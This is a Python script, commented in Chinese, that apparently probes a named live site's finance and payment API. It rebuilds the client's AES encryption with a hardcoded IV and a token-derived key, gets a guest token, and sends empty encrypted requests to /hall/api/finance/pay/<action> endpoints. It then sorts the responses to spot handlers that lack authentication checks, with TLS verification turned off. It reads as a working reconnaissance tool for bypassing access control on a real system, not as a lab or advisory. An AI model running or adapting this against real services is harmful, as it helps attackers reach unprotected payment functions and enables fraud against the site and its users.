#!/usr/bin/env python3
# 零凭据门位分类器：对 /hall/api/finance/pay/<action> 逐叶 1 发空体 chipher，按响应分档
# 前置：仅需站点公开静态 guest token（getSysInfo 下发，非身份凭据）
import base64, hashlib, json, time, requests
from Crypto.Cipher import AES

HOST  = "https://<API_DOMAIN>"     # siteCode=2958 实测 sa3rhi7u6hbj2hev0x9jy7bal.4nwka1.top
SITE  = "2958"
IV    = b"5421698523412578"
S     = requests.Session(); S.trust_env = False   # 必须直连，环境代理会造成假阴性

def pad0(b):
    r = len(b) % 16
    return b + b"\x00" * (16 - r) if r else b

def bkey(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, tok):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(bkey(tok), AES.MODE_CBC, IV).encrypt(pad0(raw))).decode()

def dec(s, tok):
    try:
        raw = base64.b64decode(s)
        if not raw or len(raw) % 16: return None
        o = AES.new(bkey(tok), AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00").decode("utf-8", "replace")
        return o if o.strip()[:1] in "{[": return o
    except Exception: return None

tok = S.get(HOST + "/hall/api/gohal/getSysInfo",
            params={"siteCode": SITE, "currency": "CNY", "language": "zh", "platformType": "web"},
            headers={"x-data-mode": "plain"}, timeout=20, verify=False).json()["data"]["token"]

HDR = {"siteCode": SITE, "currency": "CNY", "language": "zh", "x-data-mode": "chipher",
       "content-type": "text/plain", "x-version": "7.6.14"}

def probe(action, obj=None):
    r = S.post(HOST + "/hall/api/finance/pay/" + action, data=enc(obj or {}, tok),
               headers=HDR, timeout=20, verify=False)
    plain = dec(r.text, tok) or r.text
    env = {k: v for k, v in r.headers.items() if k.lower().startswith("x-env")}
    return {"action": action, "status": r.status_code, "len": len(r.content), "env": env, "plain": plain[:400]}

def classify(rec):
    """四档分类（须先跑正/负对照标定本站长度基线）"""
    if rec["status"] == 404:                              return "D-未挂载"
    if rec["len"] == 95 and "无权限" in rec["plain"]:       return "A-身份门在位(middleware)"
    if rec["len"] == 68:                                  return "C-DTO门"
    return "B-候选漏挂(直达handler)"